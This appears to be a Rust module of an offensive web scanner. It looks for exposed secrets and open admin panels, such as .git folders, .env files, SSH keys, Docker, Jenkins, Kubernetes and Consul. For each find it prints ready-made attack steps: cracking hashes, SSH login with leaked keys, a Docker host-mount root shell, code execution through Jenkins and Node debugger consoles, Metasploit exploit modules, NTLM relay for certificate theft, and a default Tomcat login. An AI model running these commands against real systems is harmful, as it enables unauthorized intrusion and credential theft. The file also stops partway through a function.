//! Things websites leave lying around: where to ask, what proves a hit, and what it gives you.
//!
//! Many servers answer 200 to everything, so a path counts only when its content proves it.

use super::site::{Page, Site, folder, without_query};
use crate::exploit::known::KNOWN;
use crate::model::{Command, Issue, Software, shell_quote};
use crate::net::printable;
use On::*;
use Proof::*;
use regex::bytes::{Captures, Regex, RegexBuilder};
use std::collections::HashSet;
use std::sync::LazyLock;

/// What kind of server a check is for.
#[derive(Debug, Clone, Copy, PartialEq, Eq)]
pub enum On {
    /// Every server. As the kind of a server: a website, no idea what it is made with.
    Any,
    Php,
    Java,
    Windows,
    /// Python, Node, Ruby, Go: nothing below is made for these.
    Other,
    /// Its front page is not a web page, so it may be a program's interface.
    Api,
    /// A product, or several that work the same: "This|That". Paths that do not start with "/" are
    /// relative to the folder it lives in.
    Product(&'static str),
}

impl On {
    fn is_for(self, product: &str) -> bool {
        matches!(self, Product(names) if names.split('|').any(|name| name == product))
    }
}

/// A match only counts when its group 2, if there is one, can be a secret: see [`counts`].
enum Proof {
    /// The answer matches.
    Shows(&'static str),
    /// The answer matches and is not a web page.
    File(&'static str),
    /// The server asks for a login, and its words match.
    Login(&'static str),
}

struct Check {
    id: &'static str,
    score: u8,
    title: &'static str,
    /// What it means and what it gives you.
    what: &'static str,
    on: On,
    paths: &'static [&'static str],
    proof: Proof,
    /// Details worth quoting: a label, and a pattern whose group 1 is the detail.
    seen: &'static [(&'static str, &'static str)],
    /// Command templates and what they do, see [`fill`].
    commands: &'static [(&'static str, &'static str)],
}

const READ: &[(&str, &str)] = &[("{curl} {url}", "read it")];
const BROWSE: &[(&str, &str)] = &[("xdg-open {url}", "open it in your browser")];
/// "DB_PASSWORD=hunter2" in a file for the shell, and its name and value.
const VARIABLE: &str =
    r#"(?m)^(?:export )?([A-Z0-9_]*(?:PASS|SECRET|KEY|TOKEN|PWD)[A-Z0-9_]*) *= *["']?([^\s"']+)"#;
/// "password": "hunter2" in any kind of settings file.
const SETTING: &str = r#"(?ix) \b((?:\w*_)?pass | \w*(?:passw(?:or)?d|passphrase|pwd|secret|token)
    | \w*(?:api|access|account|private|secret|encryption|decryption|signing|validation)[_-]?key)
    ["']?\s*[:=]\s*["']?([^\s"'<>{}\[\],;]{3,})"#;

/// The first check that fits a path wins, so the worst reading comes first.
const CHECKS: &[Check] = &[
    // Source code, secrets and backups
    Check {
        id: "web-git",
        score: 88,
        title: "The site's source code is public (.git folder)",
        what: "A Git folder was left on the web server. It holds the source code and its history, where \
               old passwords are often still readable.",
        on: Any,
        paths: &["/.git/HEAD"],
        proof: File(r"^(?:ref: refs/|[0-9a-f]{40}\s*$)"),
        seen: &[],
        commands: &[
            ("git-dumper {dir} git-loot", "download the whole repository"),
            ("git -C git-loot log -p | grep -iE 'passw|secret|token'", "search its history for secrets"),
        ],
    },
    Check {
        id: "web-svn",
        score: 86,
        title: "The site's source code is public (.svn folder)",
        what: "A Subversion folder was left on the web server. It lists every file of the site and keeps a \
               copy of each one.",
        on: Any,
        paths: &["/.svn/entries"],
        proof: File(r"^\d{1,2}\s*$"),
        seen: &[],
        commands: &[(
            "{curl} {dir}wc.db -o wc.db && sqlite3 wc.db 'select local_relpath, checksum from nodes'",
            "list every file of the site",
        )],
    },
    Check {
        id: "web-svn",
        score: 86,
        title: "The site's source code is public (.svn folder)",
        what: "An old Subversion folder was left on the web server. It lists the files and folders next to it \
               and keeps a copy of each file.",
        on: Any,
        paths: &["/.svn/entries"],
        proof: File(r"^\d{1,2}\s*\n\s*dir\b"),
        seen: &[("Files in it", r"\n([^\s<>/]+)\nfile\n")],
        commands: &[
            ("{curl} {url}", "list the files and folders"),
            ("{curl} {dir}text-base/index.php.svn-base", "read a file from the list, here index.php"),
        ],
    },
    Check {
        id: "web-env",
        score: 90,
        title: "Settings file with secrets is public (.env)",
        what: "This file holds the settings of the site. Try the passwords in it on the database, on login \
               pages and on SSH.",
        on: Any,
        paths: &["/.env"],
        proof: File(VARIABLE),
        seen: &[("Secrets in it", VARIABLE)],
        commands: READ,
    },
    Check {
        id: "web-settings",
        score: 85,
        title: "Settings file with secrets is public",
        what: "The file contains passwords or keys. Try them on the database, on login pages and on SSH.",
        on: Any,
        paths: &["/web.config", "/config.json", "/config.yml", "/docker-compose.yml", "/appsettings.json"],
        proof: File(SETTING),
        seen: &[("Secrets in it", SETTING)],
        commands: READ,
    },
    Check {
        id: "web-credentials",
        score: 93,
        title: "Stored credentials are public",
        what: "The file holds a login for a cloud account or a code server, ready to use.",
        on: Any,
        paths: &["/.aws/credentials", "/.git-credentials"],
        proof: File(r"(?m)^aws_secret_access_key\s*=|^https?://[^\s:@/]+:[^\s@/]+@"),
        seen: &[],
        commands: READ,
    },
    Check {
        id: "web-ssh-key",
        score: 94,
        title: "A private SSH key can be downloaded",
        what: "The key may log you in over SSH without a password. Look for user names on the site and in the \
               key's comment.",
        on: Any,
        paths: &["/id_rsa", "/.ssh/id_rsa"],
        proof: File(r"-----BEGIN [A-Z ]*PRIVATE KEY-----"),
        seen: &[],
        commands: &[
            (
                "{curl} {url} -o id_rsa && chmod 600 id_rsa && ssh-keygen -y -f id_rsa",
                "save the key and see its comment",
            ),
            ("ssh -i id_rsa root@{ip}", "log in with it, trying each user name you find"),
        ],
    },
    Check {
        id: "web-htpasswd",
        score: 88,
        title: "Password hashes are public (.htpasswd)",
        what: "The file holds user names and scrambled passwords. Weak ones can be recovered on your own \
               machine with a word list.",
        on: Any,
        paths: &["/.htpasswd"],
        proof: File(r"(?m)^[\w.@-]{1,64}:(?:\$apr1\$|\$[256][abxy]?\$|\{SHA\}|[./0-9A-Za-z]{13}\s*$)"),
        seen: &[("Users", r"(?m)^([\w.@-]{1,64}):[$\{./0-9A-Za-z]")],
        commands: &[
            ("{curl} {url} -o hashes.txt", "save the hashes"),
            ("john --wordlist=/usr/share/wordlists/rockyou.txt hashes.txt", "try to recover the passwords"),
        ],
    },
    Check {
        id: "web-history",
        score: 75,
        title: "Command history is public (.bash_history)",
        what: "It shows what an administrator typed on this machine, often with file names and passwords.",
        on: Any,
        paths: &["/.bash_history"],
        proof: File(
            r"(?m)^(?:ls|cd|sudo|cat|nano|vim?|ssh|exit|mkdir|rm|clear|apt|su|mysql|wget|chmod)\b[^<>\n]*$",
        ),
        seen: &[],
        commands: READ,
    },
    Check {
        id: "web-database",
        score: 90,
        title: "A copy of the database can be downloaded",
        what: "It holds the data of the site, usually with user names and password hashes.",
        on: Any,
        paths: &["/backup.sql", "/database.sql", "/dump.sql", "/db.sql", "/db.sqlite3", "/database.db"],
        proof: File(
            r"^SQLite format 3\x00|(?m)^(?:CREATE TABLE|INSERT INTO|-- (?:MySQL|MariaDB|PostgreSQL|phpMyAdmin))",
        ),
        seen: &[("Tables", r#"CREATE TABLE (?:IF NOT EXISTS )?(?:[`"]?\w+[`"]?\.)?[`"]?(\w+)"#)],
        commands: &[("{curl} {url} -o {file}", "download it")],
    },
    Check {
        id: "web-backup",
        score: 88,
        title: "A backup archive can be downloaded",
        what: "It most likely holds the files of the site. Look for passwords in the settings files.",
        on: Any,
        paths: &["/backup.zip", "/backup.tar.gz", "/backup.tar", "/site.zip", "/www.zip", "/source.zip"],
        proof: File(r"(?s)^(?:PK\x03\x04|\x1f\x8b\x08|Rar!|7z\xbc\xaf|.{257}ustar)"),
        seen: &[],
        commands: &[("{curl} {url} -o {file}", "download it")],
    },
    Check {
        id: "web-source",
        score: 88,
        title: "Source code of a script is public",
        what: "The server runs .php files, but shows backup copies of them as plain text. Read the code for \
               passwords and mistakes.",
        on: Php,
        paths: &[
            "/index.php.bak",
            "/index.php~",
            "/index.phps",
            "/.index.php.swp",
            "/config.php.bak",
            "/config.php~",
            "/wp-config.php.bak",
        ],
        proof: File(r"<\?(?:php|=)\s|^b0VIM "),
        seen: &[],
        commands: READ,
    },
    Check {
        id: "web-ds-store",
        score: 35,
        title: "A .DS_Store file gives away file names",
        what: "macOS leaves this file in folders. It lists the files next to it, also those no page links to.",
        on: Any,
        paths: &["/.DS_Store"],
        proof: File(r"^\x00\x00\x00\x01Bud1"),
        seen: &[],
        commands: &[("{curl} {url} | strings -eb | sort -u", "show the names")],
    },
    Check {
        id: "web-notes",
        score: 65,
        title: "A forgotten text file is public",
        what: "Files with names like this often mention users, passwords or plans for the site.",
        on: Any,
        paths: &[
            "/notes.txt",
            "/note.txt",
            "/todo.txt",
            "/users.txt",
            "/password.txt",
            "/passwords.txt",
            "/creds.txt",
            "/secret.txt",
        ],
        proof: File(r"^[^\x00<]*\w{3}"),
        seen: &[("It starts with", r"^\W*(\w[^\r\n]{2,})")],
        commands: READ,
    },
    // Pages meant for developers and administrators
    Check {
        id: "web-phpinfo",
        score: 52,
        title: "PHP settings page is public (phpinfo)",
        what: "It shows the exact PHP version, the web folder and all server settings. That helps to choose \
               an exploit and to find files.",
        on: Php,
        paths: &["/phpinfo.php", "/info.php", "/test.php", "/i.php"],
        proof: Shows(r#"<title>[^<]*phpinfo\(\)|<h1 class="p">PHP Version"#),
        seen: &[
            ("System", r#">System </td><td class="v">([^<#]+(?:#\d+-\w+)?)"#),
            ("Web folder", r#"DOCUMENT_ROOT[^<]*</td><td class="v">([^<]+)"#),
        ],
        commands: BROWSE,
    },
    Check {
        id: "web-status",
        score: 52,
        title: "Apache's status page is public",
        what: "It shows which addresses visitors open, including hidden pages and other sites on this server.",
        on: Any,
        paths: &["/server-status", "/server-info"],
        proof: Shows(r"<title>Apache Status|Apache Server Status for|<title>Server Information"),
        seen: &[("Opened lately", r"<td nowrap>(?:GET|POST) (/[^\s<]{2,})")],
        commands: BROWSE,
    },
    Check {
        id: "python-console",
        score: 97,
        title: "A Python console is open to everyone",
        what: "The Werkzeug debugger runs any Python code you type into this page, so you can run commands on \
               the server.",
        on: Any,
        paths: &["/console"],
        proof: Shows(r"EVALEX = true,\s*(?:EVALEX_TRUSTED = true|SECRET)"),
        seen: &[],
        commands: &[("xdg-open {url}", "open it and type: __import__('os').popen('id').read()")],
    },
    Check {
        id: "python-console",
        score: 45,
        title: "Python console, locked with a PIN",
        what: "A Flask program runs in debug mode here. If you find a way to read files on the server, the PIN \
               can be calculated from them.",
        on: Any,
        paths: &["/console"],
        proof: Shows(r"EVALEX_TRUSTED = false"),
        seen: &[],
        commands: BROWSE,
    },
    Check {
        id: "graphql",
        score: 45,
        title: "GraphQL answers without a login",
        what: "GraphQL can describe itself. Ask it which data and functions it has, then ask for the users.",
        on: Any,
        paths: &["/graphql?query=%7B__typename%7D"],
        proof: File(r#""data"\s*:\s*\{\s*"__typename"|Must provide query string|GraphQL"#),
        seen: &[],
        commands: &[(
            "{curl} -g '{root}graphql?query={__schema{types{name,fields{name}}}}'",
            "list everything it knows",
        )],
    },
    Check {
        id: "api-docs",
        score: 45,
        title: "The description of an API is public",
        what: "It lists every call the site understands. Look for calls that need no login or that change users.",
        on: Any,
        paths: &[
            "/openapi.json",
            "/swagger.json",
            "/swagger/v1/swagger.json",
            "/v2/api-docs",
            "/v3/api-docs",
        ],
        proof: File(r#""(?:swagger|openapi)"\s*:\s*"\d"#),
        seen: &[("Calls", r#""(/[\w{}./-]+)"\s*:\s*\{"#)],
        commands: READ,
    },
    Check {
        id: "web-metrics",
        score: 40,
        title: "Monitoring data is public",
        what: "It shows what runs on the server, and sometimes names of users, machines and internal pages.",
        on: Any,
        paths: &["/metrics", "/debug/pprof/"],
        proof: Shows(r"(?m)^# (?:HELP|TYPE) \w|Types of profiles available"),
        seen: &[],
        commands: READ,
    },
    Check {
        id: "laravel-ignition",
        score: 80,
        title: "Laravel runs in debug mode",
        what: "Error pages show source code and settings. Older versions of this debug tool (Ignition before \
               2.5.2) also let anyone run commands, known as CVE-2021-3129.",
        on: Php,
        paths: &["/_ignition/health-check"],
        proof: File(r#""can_execute_commands""#),
        seen: &[],
        commands: READ,
    },
    Check {
        id: "laravel-log",
        score: 65,
        title: "The log file of the site is public",
        what: "It records errors with file names, settings and sometimes passwords.",
        on: Php,
        paths: &["/storage/logs/laravel.log"],
        proof: File(r"\[\d{4}-\d\d-\d\d[ T][\d:]{8}[^\]]*\] \w+\.[A-Z]+:"),
        seen: &[],
        commands: READ,
    },
    Check {
        id: "symfony-profiler",
        score: 75,
        title: "Symfony's profiler is public",
        what: "It records every request with its settings and logins, and can show files of the site.",
        on: Php,
        paths: &["/_profiler/"],
        proof: Shows(r"Symfony Profiler"),
        seen: &[],
        commands: BROWSE,
    },
    Check {
        id: "spring-env",
        score: 80,
        title: "Settings of a Spring program are public",
        what: "They contain addresses and user names. Passwords are hidden with stars, but a memory dump of the \
               program would contain them.",
        on: Java,
        paths: &["/actuator/env"],
        proof: File(r#""(?:activeProfiles|propertySources)""#),
        seen: &[],
        commands: &[
            ("{curl} {url}", "read the settings"),
            ("{curl} -O {dir}heapdump", "download the memory of the program, if that is allowed"),
        ],
    },
    Check {
        id: "spring-actuator",
        score: 55,
        title: "Management pages of a Spring program are public",
        what: "They show how the program is set up. Pages such as env, heapdump and mappings give away most.",
        on: Java,
        paths: &["/actuator"],
        proof: File(r#""_links"\s*:\s*\{"#),
        seen: &[("Pages", r#""([\w-]+)"\s*:\s*\{\s*"href""#)],
        commands: READ,
    },
    Check {
        id: "tomcat-manager",
        score: 97,
        title: "Tomcat's manager is open without a password",
        what: "It lets you upload a program (a .war file) that the server then runs.",
        on: Java,
        paths: &["/manager/html"],
        proof: Shows(r"Tomcat Web Application Manager"),
        seen: &[],
        commands: &[("xdg-open {url}", "upload a .war file at the bottom of the page")],
    },
    Check {
        id: "tomcat-manager",
        score: 42,
        title: "Tomcat's manager asks for a login",
        what: "With the right login you can upload your own program and run it. Many labs use a common one, \
               such as tomcat with password s3cret.",
        on: Java,
        paths: &["/manager/html"],
        proof: Login(r"Tomcat"),
        seen: &[],
        commands: &[(
            "{curl} -o /dev/null -w '%{http_code}\\n' -u tomcat:s3cret {url}",
            "try that login: 200 means it works",
        )],
    },
    Check {
        id: "jboss-console",
        score: 95,
        title: "JBoss can be managed without a password",
        what: "Anyone can install a program on this server through it, and so run commands.",
        on: Java,
        paths: &["/jmx-console/", "/invoker/JMXInvokerServlet"],
        proof: Shows(r"(?s)<title>JBoss JMX|jboss\.system|^\xac\xed\x00\x05.{0,60}org\.jboss"),
        seen: &[],
        commands: &[(
            "msfconsole -q -x 'use exploit/multi/http/jboss_invoke_deploy; {msf}; check'",
            "ask Metasploit if it can be used",
        )],
    },
    Check {
        id: "java-web-inf",
        score: 85,
        title: "Internal files of a Java site are public (WEB-INF)",
        what: "The server should never show this folder. The file names the classes behind each page, and those \
               can then be downloaded and read too.",
        on: Java,
        paths: &["/WEB-INF/web.xml"],
        proof: File(r"<web-app[\s>]"),
        seen: &[("Classes", r"<servlet-class>\s*([\w.$]+)")],
        commands: READ,
    },
    Check {
        id: "dotnet-trace",
        score: 75,
        title: "The error log of the site is public",
        what: "It records requests with their cookies and form data, so it may contain logins of other users.",
        on: Windows,
        paths: &["/elmah.axd", "/trace.axd"],
        proof: Shows(r"Error Log for|Application Trace"),
        seen: &[],
        commands: BROWSE,
    },
    Check {
        id: "adcs-web",
        score: 50,
        title: "Windows hands out certificates over the web (AD CS)",
        what: "If you can make another Windows machine log in to yours, that login can be passed on to this \
               page to get a certificate in its name. This attack is known as ESC8.",
        on: Windows,
        paths: &["/certsrv/"],
        proof: Login(r"(?i)NTLM|Negotiate"),
        seen: &[],
        commands: &[(
            "impacket-ntlmrelayx -t {root}certsrv/certfnsh.asp -smb2support --adcs",
            "wait for a login and pass it on",
        )],
    },
    // Control panels and data stores that should ask for a login
    Check {
        id: "phpmyadmin-open",
        score: 92,
        title: "phpMyAdmin is open without a password",
        what: "Anyone can read and change every database here. A database user with file rights can also write \
               a script into the web folder and run it.",
        on: Product("phpMyAdmin"),
        paths: &["index.php"],
        proof: Shows(r#"id="pma_navigation"|auth_type:"config""#),
        seen: &[],
        commands: BROWSE,
    },
    Check {
        id: "jenkins-script",
        score: 97,
        title: "Jenkins' script console is open to everyone",
        what: "It runs any Groovy code you type, and that includes commands on the server.",
        on: Product("Jenkins"),
        paths: &["script"],
        proof: Shows(r"(?i)groovy script|Jenkins\.instance"),
        seen: &[],
        commands: &[("xdg-open {url}", "open it and run: println 'id'.execute().text")],
    },
    Check {
        id: "jupyter-open",
        score: 97,
        title: "Jupyter Notebook is open without a password",
        what: "Anyone can open a terminal here and run commands on the server.",
        on: Product("Jupyter Notebook"),
        paths: &["api/contents"],
        proof: File(r#""type"\s*:\s*"directory""#),
        seen: &[("Files", r#""name"\s*:\s*"([^"]+)""#)],
        commands: &[("xdg-open {root}", "choose New, then Terminal")],
    },
    Check {
        id: "docker-api",
        score: 97,
        title: "Docker can be controlled by anyone",
        what: "Docker asks for no password here. You can start a container that sees the whole disk of the \
               machine, which gives you full control over it.",
        on: Product("Docker"),
        paths: &["/containers/json?all=1"],
        proof: File(r#"^\[(?:\]|\{"Id")"#),
        seen: &[("Containers", r#""Names":\["/([^"]+)"#)],
        commands: &[
            ("docker -H tcp://{host}:{port} ps -a", "list its containers"),
            ("docker -H tcp://{host}:{port} images", "list its images"),
            (
                "docker -H tcp://{host}:{port} run --rm -it -v /:/host alpine chroot /host sh",
                "get a root shell on the machine; use one of its images if alpine is missing",
            ),
        ],
    },
    Check {
        id: "node-debugger",
        score: 97,
        title: "Node.js lets anyone run code in it",
        what: "The debug port of a Node.js program is open to the network and asks for no password. Whoever \
               connects can make the program run any command.",
        on: Product("Node.js"),
        paths: &["/json/version"],
        proof: File(r#""Browser": "node\.js/"#),
        seen: &[],
        commands: &[(
            "node inspect {host}:{port}",
            "then type: exec(\"process.mainModule.require('child_process').execSync('id').toString()\")",
        )],
    },
    Check {
        id: "browser-debugger",
        score: 86,
        title: "A web browser can be controlled by anyone",
        what: "The debug port of a Chrome browser is open. Whoever connects can read the pages it shows and the \
               files on its disk, and open pages that only this machine can reach.",
        on: Api,
        paths: &["/json/version"],
        proof: File(r#""webSocketDebuggerUrl": "ws"#),
        seen: &[],
        commands: &[
            ("{curl} {root}json/list", "list the pages it has open"),
            (
                "msfconsole -q -x 'use auxiliary/gather/chrome_debugger; {msf}; set FILEPATH /etc/passwd; run'",
                "read a file from its disk",
            ),
        ],
    },
    Check {
        id: "docker-registry",
        score: 88,
        title: "Docker images can be downloaded by anyone",
        what: "Images contain the program, its source code and often passwords.",
        on: Product("Docker Registry"),
        paths: &["/v2/_catalog"],
        proof: File(r#"^\{"repositories":\["#),
        seen: &[("Images", r#""([\w./-]+)"[,\]]"#)],
        commands: &[("{curl} {url}", "list the images, then fetch one with: docker pull {host}:{port}/NAME")],
    },
    Check {
        id: "kubernetes-open",
        score: 92,
        title: "Kubernetes answers without a login",
        what: "Anyone can look into the cluster. Check if you may also read its secrets or start containers.",
        on: Product("Kubernetes"),
        paths: &["/api/v1/pods?limit=20"],
        proof: File(r#""kind"\s*:\s*"PodList""#),
        seen: &[],
        commands: &[
            (
                "kubectl --server {root} --insecure-skip-tls-verify get pods -A",
                "list what runs in the cluster",
            ),
            (
                "kubectl --server {root} --insecure-skip-tls-verify auth can-i --list",
                "see what you are allowed to do",
            ),
        ],
    },
    Check {
        id: "kubelet-open",
        score: 95,
        title: "The Kubernetes agent answers without a login",
        what: "It lists the containers on this machine, and the same port lets you run commands inside them.",
        on: Api,
        paths: &["/pods"],
        proof: File(r#""kind"\s*:\s*"PodList""#),
        seen: &[],
        commands: &[
            ("{curl} {url} | jq -r '.items[].metadata | .namespace + \"/\" + .name'", "list the containers"),
            ("kubeletctl --server {ip} --port {port} scan rce", "find those that let you run commands"),
        ],
    },
    Check {
        id: "elasticsearch-open",
        score: 88,
        title: "A search server is open without a password",
        what: "Anyone can read, change and delete the data stored here.",
        on: Product("Elasticsearch|OpenSearch"),
        paths: &["/_cat/indices"],
        proof: File(r"(?m)^(?:green|yellow|red) +\w+ +\S+"),
        seen: &[("Collections", r"(?m)^(?:green|yellow|red) +\w+ +(\S+)")],
        commands: &[
            ("{curl} '{root}_cat/indices?v'", "list the collections"),
            ("{curl} '{root}_search?pretty&size=50'", "read what is in them"),
        ],
    },
    Check {
        id: "couchdb-open",
        score: 85,
        title: "CouchDB is open without a password",
        what: "Anyone can list the databases stored here, and most likely read them too.",
        on: Product("CouchDB"),
        paths: &["/_all_dbs"],
        proof: File(r#"^\["#),
        seen: &[("Databases", r#""([^"]+)""#)],
        commands: &[
            ("{curl} {url}", "list the databases"),
            ("{curl} '{root}_users/_all_docs?include_docs=true'", "read the user accounts"),
        ],
    },
    Check {
        id: "etcd-open",
        score: 88,
        title: "etcd is open without a password",
        what: "It stores settings for other programs, often with passwords, and anyone can read them.",
        on: Product("etcd"),
        paths: &["/v2/keys/?recursive=true"],
        proof: File(r#""node"\s*:\s*\{"#),
        seen: &[("Keys", r#""key"\s*:\s*"([^"]+)""#)],
        commands: &[("{curl} {url}", "read everything")],
    },
    Check {
        id: "consul-commands",
        score: 96,
        title: "Consul lets anyone run commands",
        what: "It has no password, and script checks are switched on: whoever registers a service can make the \
               server run a command.",
        on: Product("HashiCorp Consul"),
        paths: &["/v1/agent/self"],
        proof: File(r#""Enable(?:Remote|Local)?ScriptChecks"\s*:\s*true"#),
        seen: &[],
        commands: &[(
            "msfconsole -q -x 'use exploit/multi/misc/consul_service_exec; {msf}; check'",
            "ask Metasploit if it can be used",
        )],
    },
    Check {
        id: "consul-open",
        score: 85,
        title: "Consul is open without a password",
        what: "It stores settings for other programs, often with passwords. Anyone can read and change them.",
        on: Product("HashiCorp Consul"),
        paths: &["/v1/agent/self"],
        proof: File(r#""Config"\s*:\s*\{"#),
        seen: &[],
        commands: &[("{curl} '{root}v1/kv/?recurse'", "read the stored settings")],
    },
    Check {
        id: "influxdb-open",
        score: 87,
        title: "InfluxDB is open without a password",
        what: "Anyone can read and change the data stored here.",
        on: Product("InfluxDB"),
        paths: &["/query?q=SHOW%20DATABASES"],
        proof: File(r#""series"\s*:\s*\["#),
        seen: &[("Databases", r#"[\[,]\["([^"]+)"\]"#)],
        commands: &[("influx -host {ip} -port {port} -execute 'SHOW DATABASES'", "list the databases")],
    },
    Check {
        id: "solr-open",
        score: 85,
        title: "Solr is open without a password",
        what: "Anyone can read and change its data and settings. In versions before 8.4, changing the settings \
               is enough to run commands.",
        on: Product("Apache Solr"),
        paths: &["admin/cores?wt=json"],
        proof: File(r#""status"\s*:\s*\{"#),
        seen: &[("Cores", r#""name"\s*:\s*"([^"]+)""#)],
        commands: &[("{curl} {url}", "list the cores")],
    },
    Check {
        id: "flink-upload",
        score: 95,
        title: "Apache Flink runs programs from anyone",
        what: "It has no password, and uploading is switched on. A program you upload runs on the server.",
        on: Product("Apache Flink"),
        paths: &["/config"],
        proof: File(r#""web-submit"\s*:\s*true"#),
        seen: &[],
        commands: &[(
            "msfconsole -q -x 'use exploit/multi/http/apache_flink_jar_upload_exec; {msf}; check'",
            "ask Metasploit if it can be used",
        )],
    },
    Check {
        id: "prometheus-open",
        score: 55,
        title: "Prometheus is open without a password",
        what: "It lists the machines it watches, with their internal names and addresses.",
        on: Product("Prometheus"),
        paths: &["/api/v1/targets"],
        proof: File(r#""activeTargets""#),
        seen: &[("Machines", r#""instance"\s*:\s*"([^"]+)""#)],
        commands: READ,
    },
];

/// Where applications tend to live, by the kind of server they need.
const PLACES: &[(On, &str)] = &[
    (
        Any,
        "/admin /administrator /login /portal /app /api /dashboard /blog /cms /site /wiki /dev /test /old \
         /backup /backups /files /uploads /upload /secret /private /webdav /jenkins /nagios /cgi-bin/",
    ),
    (
        Php,
        "/admin.php /login.php /wordpress /wp /joomla /drupal /phpmyadmin /phpMyAdmin /adminer.php /webmail \
         /roundcube /forum /shop /nagiosxi /cacti /zabbix /moodle",
    ),
    (Java, "/axis2/ /struts2-showcase /h2-console /solr/ /CFIDE/administrator/"),
    (Windows, "/owa/ /umbraco"),
    (Api, "/version /v2/ /api/v1/version"),
];

/// Scripts to look for once a CGI folder turned up.
pub const CGI_SCRIPTS: [&str; 6] = ["user.sh", "test.cgi", "test.sh", "status", "admin.cgi", "printenv.pl"];

/// A path to ask for, and the check it is for, if it is not just a guess at where something lives.
pub type Plan = Vec<(String, Option<usize>)>;

/// A check that came true.
#[derive(Debug, Clone, PartialEq, Eq)]
pub struct Hit {
    check: usize,
    path: String,
    /// The details found for each entry of `Check::seen`.
    seen: Vec<Vec<String>>,
}

impl Hit {
    /// Apache's status page also shows the requests of this scan, on this port and on others. Leave
    /// those out.
    pub fn forget_own_requests(&mut self, site: &Site) {
        if CHECKS[self.check].id != "web-status" {
            return;
        }
        let places = PLACES.iter().flat_map(|(_, paths)| paths.split_whitespace());
        let tried = CHECKS.iter().flat_map(|c| c.paths).copied().chain(places);
        let tried: HashSet<&str> = tried.map(|path| path.trim_end_matches('/')).collect();
        let ours = |path: &str| tried.contains(path.trim_end_matches('/')) || site.is_ours(path);
        self.seen.iter_mut().for_each(|paths| paths.retain(|path| !ours(path)));
    }

    /// Both prove the same thing, though perhaps on another site.
    pub fn same_as(&self, other: &Hit) -> bool {
        self.check == other.check
    }
}

static PROOFS: LazyLock<Vec<(Regex, Vec<Regex>)>> = LazyLock::new(|| {
    let compile =
        |pattern: &str| RegexBuilder::new(pattern).unicode(false).build().expect("built-in pattern");
    let proof = |check: &Check| match check.proof {
        Shows(pattern) | File(pattern) | Login(pattern) => compile(pattern),
    };
    CHECKS.iter().map(|c| (proof(c), c.seen.iter().map(|(_, p)| compile(p)).collect())).collect()
});

/// What to ask a server of this kind for.
pub fn plan(kind: On) -> Plan {
    let suits = |on: On| match kind {
        Any => !matches!(on, Api | Product(_)),
        Api => !matches!(on, Product(_)),
        Windows => matches!(on, Any | Windows | Php),
        _ => on == Any || on == kind,
    };
    let checks = CHECKS.iter().enumerate().filter(|(_, c)| suits(c.on));
    let checks = checks.flat_map(|(i, c)| c.paths.iter().map(move |path| (path.to_string(), Some(i))));
    let places = PLACES.iter().filter(|(on, _)| suits(*on)).flat_map(|(_, paths)| paths.split_whitespace());
    checks.chain(places.map(|path| (path.to_string(), None))).collect()
}

/// What to ask a product for that lives in the folder `base`.
pub fn plan_for(product: &str, base: &str) -> Plan {
    let checks = CHECKS.iter().enumerate().filter(|(_, c)| c.on.is_for(product));
    let full = |path: &str| if path.starts_with('/') { path.to_string() } else { format!("{base}{path}") };
    checks.flat_map(|(i, c)| c.paths.iter().map(move |path| (full(path), Some(i)))).collect()
}

/// There are questions only this product can answer.
pub fn has_checks(product: &str) -> bool {
    CHECKS.iter().any(|c| c.on.is_for(product))
}

/// Issues that are not here, among those the exploit table knows: every question about them was
/// answered, and never with the proof.
pub fn refuted(plan: &Plan, answered: &HashSet<String>, hits: &[Hit]) -> Vec<&'static str> {
    let ids = |keep: &dyn Fn(&str) -> bool| -> HashSet<&'static str> {
        plan.iter().filter(|(path, _)| keep(path)).filter_map(|(_, i)| i.map(|i| CHECKS[i].id)).collect()
    };
    let mut asked = ids(&|path| answered.contains(path));
    let unsure = ids(&|path| !answered.contains(path));
    asked.retain(|id| !unsure.contains(id) && !hits.iter().any(|hit| CHECKS[hit.check].id == *id));
    asked.retain(|id| KNOWN.iter().any(|known| known.issue == *id));
    asked.into_iter().collect()
}

/// What an answer to one of the planned requests proves, if anything.
pub fn judge(site: &Site, plan: &Plan, page: &Page) -> Option<Hit> {
    let mut checks = plan.iter().filter(|(path, _)| *path == page.asked).filter_map(|(_, check)| *check);
    let check = checks.find(|&i| proven(i, page) && !site.is_missing(page))?;
    let details = |pattern: &Regex| {
        let mut out: Vec<String> = Vec::new();
        let found = pattern.captures_iter(&page.res.body).filter(counts);
        for found in found.filter_map(|c| c.get(1)) {
            let text = printable(found.as_bytes(), 80).trim().to_string();
            if !text.is_empty() && !out.contains(&text) && out.len() < 200 {
                out.push(text);
            }
        }
        out
    };
    let seen = PROOFS[check].1.iter().map(details).collect();
    Some(Hit { check, path: page.path.clone(), seen })
}

/// "passwordReset: true" is a setting and no secret, and the PublicKeyToken in every web.config is
/// the name of a library.
fn counts(found: &Captures) -> bool {
    const HARMLESS: [&[u8]; 8] =
        [b"true", b"false", b"null", b"none", b"yes", b"no", b"undefined", b"AutoGenerate"];
    let is = |group, text: &[u8]| found.get(group).is_some_and(|m| m.as_bytes().eq_ignore_ascii_case(text));
    !HARMLESS.iter().any(|value| is(2, value)) && !is(1, b"PublicKeyToken")
}

fn proven(check: usize, page: &Page) -> bool {
    let (proof, res) = (&PROOFS[check].0, &page.res);
    let shows = || proof.captures_iter(&res.body).any(|found| counts(&found));
    match CHECKS[check].proof {
        Shows(_) => res.status == 200 && shows(),
        // GraphQL answers 400 to queries it does not like.
        File(_) => matches!(res.status, 200 | 400) && !is_web_page(&res.body) && shows(),
        Login(_) => {
            res.status == 401 && res.header_all("www-authenticate").any(|h| proof.is_match(h.as_bytes()))
        }
    }
}

/// HTML, as opposed to a file or data.
pub fn is_web_page(body: &[u8]) -> bool {
    let start = body[..body.len().min(2048)].to_ascii_lowercase();
    ["<html", "<!doctype html", "<head", "<body", "<title", "<div", "<script"]
        .iter()
        .any(|tag| memchr::memmem::find(&start, tag.as_bytes()).is_some())
}

/// One issue per problem, however many paths show it.
pub fn issues(site: &Site, hits: &[Hit]) -> Vec<Issue> {
    let mut checks: Vec<usize> = hits.iter().map(|h| h.check).collect();
    checks.sort_unstable();
    checks.dedup();
    let issue = |i: usize| {
        let check = &CHECKS[i];
        let hits: Vec<&Hit> = hits.iter().filter(|h| h.check == i).collect();
        let mut paths: Vec<&str> = hits.iter().map(|h| h.path.as_str()).collect();
        paths.dedup();
        let mut what = check.what.to_string();
        for (n, (label, _)) in check.seen.iter().enumerate() {
